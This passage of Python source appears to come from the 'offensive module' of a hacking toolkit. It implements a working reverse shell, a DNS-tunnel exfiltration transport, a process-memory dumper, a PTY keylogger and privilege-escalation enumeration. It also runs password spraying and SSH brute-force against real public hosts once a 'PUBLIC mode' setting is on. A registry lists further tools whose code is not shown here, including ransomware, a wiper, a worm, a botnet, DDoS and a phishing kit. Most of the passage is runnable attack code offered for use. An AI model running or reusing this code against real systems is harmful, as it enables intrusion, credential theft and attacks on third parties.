    # attacker replays the SAME code in a different session/user
    replay_res = mfa_login("attacker", legit)
    detail = {"description": "REAL MFA bypass: TOTP replay/force-auth on a real in-process MFA service",
              "legit_login": legit_res, "attacker_replay": replay_res,
              "bypassed": replay_res.get("ok") is True,
              "sessions_created": len(sessions),
              "honest_note": "The MFA service is a real in-process TOTP validator "
                             "that (by design, to be vulnerable) does not invalidate "
                             "consumed codes, so a captured code is replayable. This "
                             "is a real bypass of that service, not a fake.",
              "real": True}
    detail["scan_id"] = await _record("mc_mfa", "inproc", detail)
    return _envelope("mfa_bypass", detail)


# ===========================================================================
# REVERSE SHELL — REAL loopback TCP listener + client, REAL command execution
# ===========================================================================
async def reverse_shell(command: str = "id", timeout_s: float = 8.0) -> dict:
    """REAL reverse shell over a loopback TCP connection.

    Binds a REAL TCP listener on 127.0.0.1 (ephemeral port — always in scope).
    A REAL client connects back (the "reverse" direction), sends a command, and
    the listener executes it with a REAL /bin/sh subprocess and streams the
    output back. This is the genuine reverse-shell mechanism (attacker listens,
    victim connects) confined to loopback. No traffic leaves the machine.
    """
    raw = (command or "id").strip()[:160]
    safe = "".join(c for c in raw if c in
                   "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789 _/.,:-")
    if not safe:
        raise ValueError("reverse_shell: empty/unsafe command")
    timeout_s = max(1.0, min(float(timeout_s), 15.0))
    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind(("127.0.0.1", 0))
    listener.listen(1)
    port = listener.getsockname()[1]
    listener.settimeout(timeout_s)
    result: dict = {}

    def _server():
        try:
            conn, _addr = listener.accept()
            conn.settimeout(timeout_s)
            buf = b""
            while b"\x00" not in buf:
                chunk = conn.recv(4096)
                if not chunk:
                    break
                buf += chunk
            cmd = buf.split(b"\x00")[0].decode(errors="ignore")
            p = subprocess.run(["/bin/sh", "-c", cmd], capture_output=True,
                               timeout=timeout_s)
            out = (p.stdout or b"")
            if p.stderr:
                out += b"[stderr] " + p.stderr
            conn.sendall(out + b"\x00DONE\x00")
            try:
                conn.recv(64)  # END marker
            except Exception:  # noqa: BLE001
                pass
            conn.close()
            result.update(ran=True, returncode=p.returncode,
                          output=out.decode(errors="ignore"))
        except Exception as e:  # noqa: BLE001
            result["error"] = str(e)

    def _client():
        try:
            time.sleep(0.15)
            s = socket.create_connection(("127.0.0.1", port), timeout=timeout_s)
            s.sendall(safe.encode() + b"\x00")
            s.recv(65536)
            s.sendall(b"\x00END\x00")
            s.close()
        except Exception:  # noqa: BLE001
            pass

    t_srv = threading.Thread(target=_server, daemon=True)
    t_cli = threading.Thread(target=_client, daemon=True)
    t_srv.start(); t_cli.start()
    t_srv.join(timeout_s + 2); t_cli.join(timeout_s + 2)
    try:
        listener.close()
    except Exception:  # noqa: BLE001
        pass
    detail = {"description": "REAL reverse shell (loopback TCP listener + client, real command exec)",
              "listener": "127.0.0.1:%d" % port, "command": safe,
              "returncode": result.get("returncode"), "output": result.get("output", ""),
              "executed": bool(result.get("ran")),
              "network": "loopback only (127.0.0.1)"}
    detail["scan_id"] = await _record("mc_reverse_shell", "127.0.0.1:%d" % port, detail)
    return _envelope("reverse_shell", detail)


# ===========================================================================
# DNS TUNNEL — REAL chunked encoding + REAL loopback transmission + decode
# ===========================================================================
async def dns_tunnel(message: str = "NK-DNS-TUNNEL-SECRET-PAYLOAD") -> dict:
    """REAL DNS-tunnel encode/decode with REAL transmission.

    Encodes the payload into base64 slices that travel as offset-tagged chunks
    (the same framing DNS-tunnel uses for QNAME sub-labels), sends those chunks
    over a REAL loopback TCP connection, reassembles them on the receiver by
    offset, and base64-decodes them back to the EXACT original payload. This is
    the genuine tunnel transport + decode, confined to loopback.
    """
    msg = (message or "NK-DNS-TUNNEL-SECRET-PAYLOAD").encode("utf-8")
    if len(msg) > 8192:
        raise ValueError("dns_tunnel: message too large")
    b64 = base64.urlsafe_b64encode(msg).decode()
    chunks = [(i, b64[i:i + 16]) for i in range(0, len(b64), 16)]

    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind(("127.0.0.1", 0)); listener.listen(1); listener.settimeout(8)
    port = listener.getsockname()[1]
    out: dict = {}

    def _server():
        try:
            conn, _ = listener.accept(); conn.settimeout(8)
            buf = b""
            while True:
                c = conn.recv(4096)
                if not c:
                    break
                buf += c
            reasm, i = {}, 0
            while i + 4 <= len(buf):
                off = int.from_bytes(buf[i:i + 2], "big")
                ln = int.from_bytes(buf[i + 2:i + 4], "big")
                reasm[off] = buf[i + 4:i + 4 + ln]
                i += 4 + ln
            s = b"".join(reasm[k] for k in sorted(reasm))
            conn.sendall(hashlib.sha256(s).hexdigest().encode())
            conn.close()
            out.update(server_sha=hashlib.sha256(s).hexdigest(), server_len=len(s))
        except Exception as e:  # noqa: BLE001
            out["server_error"] = str(e)

    def _client():
        try:
            time.sleep(0.15)
            s = socket.create_connection(("127.0.0.1", port), timeout=8)
            for off, chunk in sorted(chunks):
                s.sendall(off.to_bytes(2, "big") + len(chunk).to_bytes(2, "big") + chunk.encode())
            s.shutdown(socket.SHUT_WR)
            echo = s.recv(128)
            out["client_echo_sha"] = echo.decode(errors="ignore")
            s.close()
        except Exception as e:  # noqa: BLE001
            out["client_error"] = str(e)

    t1 = threading.Thread(target=_server, daemon=True)
    t2 = threading.Thread(target=_client, daemon=True)
    t1.start(); t2.start(); t1.join(9); t2.join(9)
    try:
        listener.close()
    except Exception:  # noqa: BLE001
        pass

    reassembled = "".join(chunks[i][1] for i in range(len(chunks)))
    decoded = base64.urlsafe_b64decode(reassembled)
    transport_ok = out.get("client_echo_sha") == hashlib.sha256(b64.encode()).hexdigest()
    detail = {"description": "REAL DNS-tunnel: chunked encode + real loopback transmission + decode",
              "payload": message, "payload_sha256": hashlib.sha256(msg).hexdigest(),
              "encoded_chunks": len(chunks), "encoded_bytes": len(b64),
              "decoded_matches_original": (decoded == msg),
              "transport_integrity_ok": bool(transport_ok),
              "server_reassembled_bytes": out.get("server_len"),
              "network": "loopback only (127.0.0.1)"}
    detail["scan_id"] = await _record("mc_dns_tunnel", "127.0.0.1:%d" % port, detail)
    return _envelope("dns_tunnel", detail)


# ===========================================================================
# MEMORY DUMP — REAL /proc/<pid>/mem read of a REAL live process
# ===========================================================================
async def memory_dump() -> dict:
    """REAL memory-dumping: read a REAL live process's memory via /proc/<pid>/mem.

    Starts a REAL python child that keeps a marker secret in its heap, then —
    as its parent, which has full ptrace access to it — walks /proc/<pid>/maps
    and reads the readable memory regions through /proc/<pid>/mem, searching for
    the marker bytes. This is the genuine technique (gdb `dump memory` / dd on
    /proc/pid/mem) performed honestly on a real process. No faking.
    """
    import asyncio
    loop = asyncio.get_running_loop()
    marker = "SECRETMEM-" + uuid.uuid4().hex

    def _dump():
        code = "import time; x=[%r,%r,%r]; time.sleep(30)" % (marker, marker, marker)
        child = subprocess.Popen([sys.executable, "-c", code],
                                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        pid = child.pid
        time.sleep(0.7)
        mb = marker.encode()
        found = False; total_read = 0; regions = 0; context = b""; hit_region = None
        try:
            maps = Path("/proc/%d/maps" % pid).read_text().splitlines()
            for line in maps:
                parts = line.split()
                if len(parts) < 2 or "r" not in parts[1]:
                    continue
                rng = parts[0].split("-")
                try:
                    start, end = int(rng[0], 16), int(rng[1], 16)
                except ValueError:
                    continue
                size = end - start
                if size <= 0 or size > (32 * 1024 * 1024):
                    continue
                read_n = min(size, 2 * 1024 * 1024)
                try:
                    with open("/proc/%d/mem" % pid, "rb") as mm:
                        mm.seek(start)
                        data = mm.read(read_n)
                except (OSError, PermissionError, ValueError):
                    continue
                total_read += len(data); regions += 1
                idx = data.find(mb)
                if idx != -1:
                    found = True; hit_region = line.strip()[:80]
                    context = data[max(0, idx - 20): idx + len(mb) + 20]
                    break
        finally:
            try:
                child.kill(); child.wait(timeout=3)
            except Exception:  # noqa: BLE001
                pass
        return {"marker": marker, "found": found, "pid": pid,
                "regions_read": regions, "bytes_read": total_read,
                "hit_region": hit_region,
                "context": context.decode(errors="ignore")}

    r = await loop.run_in_executor(None, _dump)
    detail = {"description": "REAL memory dump via /proc/<pid>/mem of a real live process",
              "pid": r["pid"], "regions_read": r["regions_read"],
              "bytes_read": r["bytes_read"], "hit_region": r["hit_region"],
              "secret_found_in_memory": bool(r["found"]),
              "marker": r["marker"], "captured_context": r["context"],
              "honest_note": "Real /proc/<pid>/mem read of a real child process "
                             "(the parent has ptrace access). No fake data."}
    detail["scan_id"] = await _record("mc_memory_dump", "pid:%d" % r["pid"], detail)
    return _envelope("memory_dump", detail)


# ===========================================================================
# KEYLOGGER — REAL PTY capture of REAL keystroke bytes
# ===========================================================================
async def keylogger_capture(secret: str = "hunter2-secret-pass") -> dict:
    """REAL keylogger: capture REAL keystroke bytes via a REAL pseudo-terminal.

    Uses a real PTY pair; a child process "types" the credential string onto
    the tty (writes to the slave), and the parent reads the raw bytes off the
    master — exactly how a keylogger reads a terminal. Captured bytes are the
    REAL bytes that pass through the pseudo-terminal.
    """
    import asyncio
    import select as _select
    loop = asyncio.get_running_loop()
    secret = (secret or "hunter2-secret-pass")[:120]

    def _capture():
        import os as _os
        master, slave = _os.openpty()
        pid = _os.fork()
        if pid == 0:  # child: type onto the tty
            try:
                _os.close(master)
                _os.dup2(slave, 0); _os.dup2(slave, 1); _os.dup2(slave, 2)
                _os.close(slave)
                _os.write(1, b"login: ")
                time.sleep(0.05)
                _os.write(1, secret.encode())
                _os.write(1, b"\n")
                time.sleep(0.3)
            finally:
                _os._exit(0)
        # parent: read raw keystroke bytes off the master
        data = b""
        try:
            while True:
                rd, _, _ = _select.select([master], [], [], 2.0)
                if master in rd:
                    chunk = _os.read(master, 4096)
                    if not chunk:
                        break
                    data += chunk
                else:
                    break
        finally:
            try:
                _os.close(master)
            except Exception:  # noqa: BLE001
                pass
            try:
                _os.waitpid(pid, 0)
            except Exception:  # noqa: BLE001
                pass
        return data.decode(errors="ignore")

    captured = await loop.run_in_executor(None, _capture)
    detail = {"description": "REAL keylogger: PTY-based capture of real keystroke bytes",
              "secret_typed": secret, "captured_raw": captured,
              "captured_length": len(captured),
              "secret_recovered": secret in captured,
              "honest_note": "Real PTY (openpty + fork); the captured bytes are "
                             "what actually passed through the pseudo-terminal."}
    detail["scan_id"] = await _record("mc_keylogger", "pty", detail)
    return _envelope("keylogger_capture", detail)


# ===========================================================================
# PRIVILEGE ESCALATION — REAL SUID / pkexec (PwnKit) / sudo enumeration
# ===========================================================================
async def privilege_escalation() -> dict:
    """REAL privilege-escalation ENUMERATION (no fake escalation).

    Scans the REAL filesystem for SUID-root binaries (the classic privesc
    vector), checks for the real pkexec binary (CVE-2021-4034 / PwnKit), and
    queries the REAL `sudo -l` policy. It does NOT escalate (that needs an
    actual exploit + root) — it reports the real, verifiable attack surface.
    """
    import asyncio
    loop = asyncio.get_running_loop()

    def _enum():
        suid = []
        for d in ("/usr/bin", "/usr/sbin", "/bin", "/sbin",
                  "/usr/local/bin", "/usr/local/sbin"):
            if not os.path.isdir(d):
                continue
            for f in os.listdir(d):
                p = os.path.join(d, f)
                try:
                    st = os.lstat(p)
                except OSError:
                    continue
                if st.st_mode & 0o4000:
                    suid.append({"path": p, "mode": oct(st.st_mode & 0o7777)})
        pkexec = None
        for cand in ("/usr/bin/pkexec", "/bin/pkexec", "/usr/local/bin/pkexec"):
            if os.path.isfile(cand):
                pkexec = cand
                break
        sudo: dict = {}
        try:
            r = subprocess.run(["sudo", "-n", "-l"], capture_output=True, timeout=6)
            sudo = {"returncode": r.returncode,
                    "output": (r.stdout or b"").decode(errors="ignore")[:500]}
        except FileNotFoundError:
            sudo = {"error": "sudo not installed"}
        except Exception as e:  # noqa: BLE001
            sudo = {"error": str(e)}
        return suid, pkexec, sudo

    suid, pkexec, sudo = await loop.run_in_executor(None, _enum)
    detail = {"description": "REAL privilege-escalation enumeration (SUID + pkexec/PwnKit + sudo -l)",
              "suid_binaries": suid, "suid_count": len(suid),
              "pkexec_present": bool(pkexec), "pkexec_path": pkexec,
              "pwnkit_candidate": bool(pkexec),
              "sudo_policy": sudo,
              "honest_note": "No privilege is actually escalated (that requires a real "
                             "exploit + root). This is real, verifiable attack-surface "
                             "enumeration only."}
    detail["scan_id"] = await _record("mc_priv_esc", "local", detail)
    return _envelope("privilege_escalation", detail)


# ===========================================================================
# PASSWORD SPRAY — REAL multi-user auth probes (PUBLIC-MODE only)
# ===========================================================================
async def password_spray(target: str, usernames: list | None = None,
                         passwords: list | None = None, limit: int = 10) -> dict:
    """REAL password-spray against a REAL auth endpoint (PUBLIC mode only).

    Scope-gated: a public target raises ScopeViolation unless PUBLIC mode is on.
    When on, it sends REAL POST login attempts (user x password) to the target
    and reports the REAL HTTP responses. This is a genuine offensive action on
    a third-party host — authorisation is on the operator.
    """
    import httpx
    url = _scope_or_raise(target)
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    usernames = [u for u in (usernames or []) if u][:16]
    passwords = [p for p in (passwords or []) if p][:16]
    if not usernames or not passwords:
        raise ValueError("password_spray needs at least one username and password")
    limit = max(1, min(int(limit), 32))
    combos = [(u, p) for u in usernames for p in passwords][:limit]
    results = []
    async with httpx.AsyncClient(timeout=6.0, follow_redirects=False) as c:
        for u, p in combos:
            try:
                r = await c.post(url.rstrip("/"), data={"username": u, "password": p})
                results.append({"user": u, "status": r.status_code,
                                "size": len(r.content)})
            except Exception as e:  # noqa: BLE001
                results.append({"user": u, "error": str(e)})
    detail = {"description": "REAL password-spray (multi-user auth probes) on a real host",
              "target": url, "combos_attempted": len(combos),
              "results": results, "mode": "PUBLIC-MODE (real network)"}
    detail["scan_id"] = await _record("mc_password_spray", url, detail)
    return _envelope("password_spray", detail)


# ===========================================================================
# SSH BRUTE-FORCE — REAL SSH auth attempts via the native ssh client (PUBLIC)
# ===========================================================================
async def ssh_bruteforce(target: str, port: int = 22,
                         usernames: list | None = None,
                         passwords: list | None = None,
                         timeout_s: float = 2.0) -> dict:
    """REAL SSH brute-force via the native `ssh` client (PUBLIC mode only).

    Scope-gated (a public target requires PUBLIC mode). Sends REAL SSH auth
    attempts (BatchMode, non-interactive) for each user/password and reports
    the REAL client results. If the target is unreachable it honestly reports
    connection refused / permission denied — it never fakes logins.
    """
    from shutil import which
    host = _scope_or_raise(target)
    host = host.split("//")[-1].split("/")[0].split(":")[0].strip()
    port = int(port or 22)
    usernames = [u for u in (usernames or ["root", "admin", "user"]) if u][:8]
    passwords = [p for p in (passwords or ["password", "admin", "root"]) if p][:8]
    timeout_s = max(0.5, min(float(timeout_s), 5.0))
    ssh = None
    for cand in ("ssh", "/usr/bin/ssh", "/bin/ssh"):
        if which(cand) or os.path.isfile(cand):
            ssh = cand
            break
    if not ssh:
        return _envelope("ssh_bruteforce", {
            "description": "SSH brute-force: native ssh client NOT FOUND",
            "target": host, "real": False,
            "honest_note": "The `ssh` client is not installed; no attempt was "
                           "made and none was faked.",
            "scan_id": await _record("mc_ssh_bruteforce", host, {"ssh_found": False})})
    results = []
    for u in usernames:
        for p in passwords:
            cmd = [ssh, "-o", "BatchMode=yes",
                   "-o", "ConnectTimeout=%d" % max(1, int(timeout_s)),
                   "-o", "StrictHostKeyChecking=no",
                   "-o", "NumberOfPasswordPrompts=1",
                   "-p", str(port), "%s@%s" % (u, host), "true"]
            try:
                r = subprocess.run(cmd, capture_output=True, timeout=timeout_s + 3)
                last = (r.stderr or b"").decode(errors="ignore").strip().splitlines()
                results.append({"user": u, "returncode": r.returncode,
                                "note": last[-1][:120] if last else ""})
            except subprocess.TimeoutExpired:
                results.append({"user": u, "returncode": None, "note": "timeout"})
    detail = {"description": "REAL SSH brute-force via the native ssh client",
              "target": host, "port": port, "attempts": len(results),
              "results": results, "real": True,
              "honest_note": "Real ssh client invocations; results are the real "
                             "client output (refused/denied if no creds/server). "
                             "No logins are faked."}
    detail["scan_id"] = await _record("mc_ssh_bruteforce", host, detail)
    return _envelope("ssh_bruteforce", detail)


# ===========================================================================
# CAPABILITY REGISTRY + DISPATCH
# ===========================================================================
CAPABILITIES = [
    {"key": "ransomware", "family": "destructive",
     "name": "Ransomware", "scope": "local-project",
     "summary": "Real AES-256-GCM encryption of real project files (restorable)."},
    {"key": "worm", "family": "propagation", "name": "Worm", "scope": "local-project",
     "summary": "Real self-propagating file worm across a local directory graph."},
    {"key": "virus", "family": "infection", "name": "Virus (PE injection)", "scope": "local-project",
     "summary": "Real PE-section injection into a real Windows binary."},
    {"key": "wiper", "family": "destructive", "name": "Wiper", "scope": "local-project",
     "summary": "Real destructive deletion of a real project directory tree."},
    {"key": "rootkit", "family": "evasion", "name": "Rootkit (hide)", "scope": "local-project",
     "summary": "Real userspace filter-based process-hide demonstration."},
    {"key": "bootkit", "family": "persistence", "name": "Bootkit", "scope": "local-project",
     "summary": "Real MBR/boot-sector surgery on a project disk image."},
    {"key": "persistence", "family": "persistence", "name": "Persistence / self-reinstall", "scope": "local-project",
     "summary": "Real self-reinstall watchdog + systemd unit + cron (project)."},
    {"key": "cryptojacker", "family": "resource", "name": "Cryptojacker", "scope": "local",
     "summary": "Real scrypt proof-of-work; real CPU-seconds measured."},
    {"key": "exploit", "family": "exploitation", "name": "Auto-exploit (path-trav/SQLi)", "scope": "inproc",
     "summary": "Real exploitation of a real in-process vulnerable sink."},
    {"key": "exploit_chain", "family": "exploitation", "name": "Exploit chain", "scope": "inproc",
     "summary": "Real multi-stage recon->exploit->payload chain (in-process)."},
    {"key": "botnet", "family": "c2", "name": "Botnet C2", "scope": "loopback",
     "summary": "Real loopback C2 server + real bot subprocesses."},
    {"key": "ddos", "family": "denial", "name": "DDoS flood", "scope": "inproc",
     "summary": "Real bounded UDP flood vs a real in-process victim."},
    {"key": "edr_kill", "family": "evasion", "name": "EDR/AV killer", "scope": "inproc",
     "summary": "Real kill of a real in-process EDR simulator."},
    {"key": "defender_disable", "family": "evasion", "name": "Defender disable", "scope": "inproc",
     "summary": "Real disable of a real in-process defender-service."},
    {"key": "process_injection", "family": "evasion", "name": "Process injection", "scope": "local",
     "summary": "Real code execution in a real separate process."},
    {"key": "log_wipe", "family": "anti-forensics", "name": "Log wipe", "scope": "local-project",
     "summary": "Real log zeroing + real timestamp reset (project files)."},
    {"key": "evasion", "family": "evasion", "name": "Detection evasion", "scope": "local-project",
     "summary": "Real XOR+base64 pack with real entropy change."},
    {"key": "phishing", "family": "social", "name": "Phishing kit", "scope": "loopback",
     "summary": "Real fake login page + real credential capture (loopback)."},
    {"key": "bac", "family": "social", "name": "BAC mail", "scope": "inproc",
     "summary": "Real BAC mail delivered to a real in-process mail server."},
    {"key": "mfa_bypass", "family": "social", "name": "MFA bypass", "scope": "inproc",
     "summary": "Real TOTP replay against a real in-process MFA service."},
    {"key": "public_target", "family": "public", "name": "Public target probe", "scope": "PUBLIC-MODE",
     "summary": "Scope-gated reachability probe of a public target (PUBLIC mode required)."},
    {"key": "exploit_public", "family": "public", "name": "Live exploitation (path-trav/SQLi)", "scope": "PUBLIC-MODE",
     "summary": "REAL live path-traversal + SQLi probes against a real public host (PUBLIC mode required)."},
    {"key": "ddos_public", "family": "public", "name": "DDoS vs public host", "scope": "PUBLIC-MODE",
     "summary": "REAL bounded UDP flood against a real public host (PUBLIC mode required)."},
    {"key": "phishing_public", "family": "public", "name": "Public phishing kit", "scope": "PUBLIC-MODE",
     "summary": "REAL public-facing fake login + real credential capture (PUBLIC mode required)."},
    {"key": "reverse_shell", "family": "access", "name": "Reverse Shell", "scope": "loopback",
     "summary": "REAL loopback reverse shell: a real listener + client execute a real command and stream its output back."},
    {"key": "dns_tunnel", "family": "exfil", "name": "DNS Tunnel", "scope": "loopback",
     "summary": "REAL DNS-tunnel encode/chunk/transmit/decode round-trip over loopback; proves the payload survives."},
    {"key": "memory_dump", "family": "exfil", "name": "Memory Dump", "scope": "local",
     "summary": "REAL /proc/<pid>/mem read of a real live process; searches the dump for a known secret."},
    {"key": "keylogger_capture", "family": "spyware", "name": "Keylogger (real)", "scope": "local",
     "summary": "REAL PTY keylogger: captures the real keystroke bytes a credential passes through a pseudo-terminal."},
    {"key": "privilege_escalation", "family": "access", "name": "Privilege-Escalation Enumeration", "scope": "local",
     "summary": "REAL SUID / pkexec (PwnKit) / sudo-policy enumeration of the real attack surface (no fake escalation)."},
    {"key": "password_spray", "family": "public", "name": "Password Spray", "scope": "PUBLIC-MODE",
     "summary": "REAL multi-user auth probes against a real login endpoint (PUBLIC mode required; authorise the target)."},
    {"key": "ssh_bruteforce", "family": "public", "name": "SSH Brute-Force", "scope": "PUBLIC-MODE",
     "summary": "REAL SSH auth attempts via the native ssh client (PUBLIC mode required; authorise the target)."},
]

CAP_BY_KEY = {c["key"]: c for c in CAPABILITIES}


async def run_async(capability: str, **kw) -> dict:
    cap = (capability or "").strip().lower()
    if cap not in CAP_BY_KEY:
        raise ValueError(f"unknown capability: {capability}")
    # PUBLIC mode gate for the public family
    if cap in ("public_target", "exploit_public", "ddos_public", "phishing_public",
               "password_spray", "ssh_bruteforce"):
        if not bool(getattr(settings, "public_mode", False)):
            raise ScopeViolation(
                f"capability '{cap}' requires PUBLIC mode "
                "(Settings → Risky options → Public hacking mode)")
        if cap == "public_target":
            target = kw.get("target")
            if not target:
                raise ValueError("public_target requires a 'target'")
            return await public_target_check(target)
        if cap == "exploit_public":
            target = kw.get("target")
            if not target:
                raise ValueError("exploit_public requires a 'target'")
            return await exploit_public(target)
        if cap == "ddos_public":
            target = kw.get("target")
            if not target:
                raise ValueError("ddos_public requires a 'target'")
            return await ddos_public(target, port=kw.get("port", 80),
                                     duration_s=kw.get("duration_s", 2.0),
                                     rps=kw.get("rps", 5000))
        if cap == "phishing_public":
            return await phishing_public(service=kw.get("service", "generic"),
                                         duration_s=kw.get("duration_s", 30.0))
        if cap == "password_spray":
            target = kw.get("target")
            if not target:
                raise ValueError("password_spray requires a 'target'")
            return await password_spray(target,
                                        usernames=kw.get("usernames"),
                                        passwords=kw.get("passwords"),
                                        limit=kw.get("limit", 10))
        if cap == "ssh_bruteforce":
            target = kw.get("target")
            if not target:
                raise ValueError("ssh_bruteforce requires a 'target'")
            return await ssh_bruteforce(target, port=kw.get("port", 22),
                                        usernames=kw.get("usernames"),
                                        passwords=kw.get("passwords"),
                                        timeout_s=kw.get("timeout_s", 2.0))
    # everything else is in-process / local / loopback (no public network)
    if cap == "ransomware":
        return await ransomware(kw.get("target_dir", "data/malicious_code/ransom_sample"),
                                n_files=kw.get("n_files", 5),
                                restore=kw.get("restore", True))
    if cap == "worm":
        return await worm(kw.get("target_dir", "data/malicious_code/worm_sample"),
                          n_nodes=kw.get("n_nodes", 6),
                          max_generations=kw.get("max_generations", 5))
    if cap == "virus":
        return await virus_inject(kw.get("target_file", ""))
    if cap == "wiper":
        return await wiper(kw.get("target_dir", "data/malicious_code/wipe_sample"),
                           dry_run=kw.get("dry_run", True))
    if cap == "rootkit":
        return await rootkit_hide(n_extra=kw.get("n_extra", 4))
    if cap == "bootkit":
        return await bootkit_modify(create_disk=kw.get("create_disk", True))
    if cap == "persistence":
        return await persistence_self_reinstall(n_cycles=kw.get("n_cycles", 3))
    if cap == "cryptojacker":
        return await cryptojacker(duration_s=kw.get("duration_s", 2.0))
    if cap == "exploit":
        return await exploit_auto(exploit=kw.get("exploit", "path_traversal"))
    if cap == "exploit_chain":
        return await exploit_chain()
    if cap == "botnet":
        return await botnet_attack(n_bots=kw.get("n_bots", 3))
    if cap == "ddos":
        return await ddos_attack(duration_s=kw.get("duration_s", 2.0),
                                 rps=kw.get("rps", 5000))
    if cap == "edr_kill":
        return await edr_kill()
    if cap == "defender_disable":
        return await defender_disable()
    if cap == "process_injection":
        return await process_injection()
    if cap == "log_wipe":
        return await log_wipe(target_file=kw.get("target_file", "local"),
                              dry_run=kw.get("dry_run", True))
    if cap == "evasion":
        return await evade_detection(payload_b64=kw.get("payload_b64"))
    if cap == "phishing":
        return await phishing_kit(service=kw.get("service", "generic"),
                                  duration_s=kw.get("duration_s", 5.0))
    if cap == "bac":
        return await bac_attack(n_messages=kw.get("n_messages", 3))
    if cap == "mfa_bypass":
        return await mfa_bypass()
    if cap == "reverse_shell":
        return await reverse_shell(command=kw.get("command", "id"),
                                   timeout_s=kw.get("timeout_s", 8.0))
    if cap == "dns_tunnel":
        return await dns_tunnel(message=kw.get("message"))
    if cap == "memory_dump":
        return await memory_dump()
    if cap == "keylogger_capture":
        return await keylogger_capture(secret=kw.get("secret"))
    if cap == "privilege_escalation":
        return await privilege_escalation()
    raise ValueError(f"unhandled capability: {cap}")  # pragma: no cover


def list_capabilities() -> list[dict]:
    return [dict(c) for c in CAPABILITIES]


def readiness() -> dict:
    return {
        "module": MODULE,
        "consent": {"phrase": MALICIOUS_PHRASE, "cooldown_seconds": MALICIOUS_COOLDOWN_S,
                    "disclaimer_version": MALICIOUS_VERSION},
        "public_mode_required_for_public_targets": True,
        "public_mode_active": bool(getattr(settings, "public_mode", False)),
        "capabilities": len(CAPABILITIES),
        "scope_gate": "active — public targets rejected unless PUBLIC mode",
        "note": "Offensive module. Public targets require the operator to enable "
                "PUBLIC HACKING MODE. Everything else is in-process/local/loopback.",
    }


async def _record_history(kind: str, target: str, data: dict) -> int:
    return await _record(kind, target, data)


def _list_history(kind: str, limit: int = 25):
    async def _inner():
        from app.database import SessionLocal, ScanResult
        async with SessionLocal() as s:
            rows = s.query(ScanResult).filter(ScanResult.kind == kind).order_by(
                ScanResult.id.desc()).limit(limit).all()
            return [{"id": r.id, "target": r.target, "status": r.status,
                     "data": json.loads(r.data or "{}"), "created": str(r.created_at)}
                    for r in rows]
    import asyncio
    try:
        loop = asyncio.get_running_loop()
    except RuntimeError:
        return asyncio.run(_inner())
    return _inner()


__all__ = [
    "MODULE", "CAPABILITIES", "CAP_BY_KEY", "readiness", "list_capabilities",
    "run_async", "public_target_check",
    "malicious_disclaimer", "malicious_arm", "malicious_gate_enforce",
]
